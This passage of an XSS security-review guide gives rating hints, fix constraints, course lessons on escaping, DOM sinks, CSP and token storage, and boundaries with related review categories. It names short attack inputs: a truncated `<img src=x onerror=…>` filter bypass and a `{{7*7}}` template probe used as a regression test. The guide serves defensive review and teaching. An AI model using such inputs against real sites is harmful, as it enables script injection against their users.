- **Rating hints:** Equivalent to reflected or stored XSS (full JS execution): likelihood High when the reflected value is linkable, impact High.
- **Fix constraints (for remediation tasks):** Add `v-pre`/`ng-non-bindable` only on user-content containers so interactive bindings elsewhere keep working. Regression test: a value `{{7*7}}` renders literally as `{{7*7}}`, not `49`.

## Course lessons & pitfalls (quick reference)
- **Sanitation is primary, validation is optional.** "You can use input validation if you want to, but independent of this you must ALWAYS perform data sanitation" (L08 v02). Sanitation works even when validation rules are relaxed later or critical characters are legitimate.
- **Sanitize data from every external component, not only users.** This includes the DB, files, CSV imports, admin or product-manager tools and third-party systems. The Marketplace stored XSS came from a product description in `cart.html` rendered with `th:utext` (L08 v02, L04 P3 s44).
- **Thymeleaf `th:text` escapes and `th:utext` does not.** Secure defaults mean findings are opt-outs. JSP needs an explicit flag (`<c:out>`), so "understand the technology you are using" (L08).
- **SAST tools missed the Thymeleaf XSS** because they did not understand the view technology. Read every template. Inconsistent escaping of the same field is a strong signal (L04 P3 s42-44). Reflected XSS suits both SAST and DAST (Exam Q4a).
- **Denylisting fails.** `<script>` filters are bypassed by `<img src=x onerror=…>` (Lab 4.7). Angular ignores injected `<script>` but runs `onerror` (L09 s62). Escaping only `"` fails because attackers use `'` (Lab 8 Ch1).
- **DOM XSS through the `#` fragment never reaches the server.** No WAF, server-side validation or log sees it. CSP does not help when the legitimate script does the writing. `unescape`/`eval` are the classic sinks (L04 P2 s42-46; Lab 4.4).
- **In SPAs, server-side XSS is "no issue", but DOM-based and client XSS are.** The REST API returns raw data, and the client must neutralize it. A route parameter turns a hard-to-exploit XSS into a one-click link (L09 s60-64).
- **Angular `{{ }}` is safe; `[innerHTML]` plus `bypassSecurityTrustHtml` (the "safe" pipe) is not.** "Inform yourself how to prevent XSS" in other frameworks (L09 s65).
- **A wrong Content-Type is the root cause on its own.** JSON served as `text/html` executes embedded script when the URL is opened (Lab 8 Ch1). SVG is XML and can carry script (Lab 4.6).
- **The encoding attack (v06) needed three things:** an allowlist that permits `%`, URL-decoding after validation, and `th:utext`. Rules: don't decode; if you must, decode first, then validate; rely on sink defenses (L08 v06). An allowlist that excludes `<>"'` does stop stored XSS as written (Exam Q4g).
- **HttpOnly only stops cookie theft.** XSS can still send authenticated requests. Tokens in localStorage are stolen (Labs 4.3/4.5/4.6). sessionStorage is the course's "best option" because a link-opened tab has an empty store (L04 P2 s25/s35; L08 v05; L09 s58, s64).
- **CSP, browser XSS auditors and CSRF tokens are second lines only.** CSP does not stop HTML injection or DOM XSS performed by trusted scripts. CSRF tokens never stop stored XSS (L04 P2 s36-38, s44; App s33; P3 s28).
- **HTML injection is weaker than XSS but more common** where only script tags are filtered (a fake login form) (L04 App s33-36).
- **Reflected XSS is the most common type and can be found automatically. Stored XSS needs no click** and hits privileged users in admin areas (L04 P2 s22, s31 notes; L08 v06).

## Boundaries
- **VAL** covers general input validation, allowlists and canonicalization (validate-after-decode in general). XSS-09 only judges whether validation or filtering is wrongly used as the XSS defense.
- **INJ** covers server-side template injection (user-controlled template *source*, e.g. `render_template_string(user)`), server-side `eval`, JSON/XML injection and CRLF/header injection. XSS-16 covers only client-side template compilation.
- **WEB** covers the security header baseline: whether a CSP is present and where it is deployed, frame-ancestors/clickjacking (WEB-12, WEB-13), the `nosniff` header (WEB-14), CSRF, CORS, open redirects (WEB-09) and the `postMessage` origin check (WEB-17). XSS-15 judges only CSP's `script-src` effectiveness against injection. XSS-08 covers only script execution through URL schemes.
- **SESS** owns cookie flag configuration (HttpOnly/Secure/expiry) and session lifecycle; SameSite as a CSRF defense is WEB-06. XSS-14 assesses only XSS blast radius (JS-readable tokens and web storage).
- **FILE** covers upload type validation, storage location, path traversal and executable uploads. XSS-12 covers only the inline serving of active content to browsers.
- **AUTHN** covers token issuance and validation (JWT).
- **ERR** covers information leakage in error pages. Reflected input in an error page is XSS here.
- **MOB** covers WebView JavaScript bridges and mobile token storage.
- **CFG** covers outdated sanitizer or framework versions (dependency review).
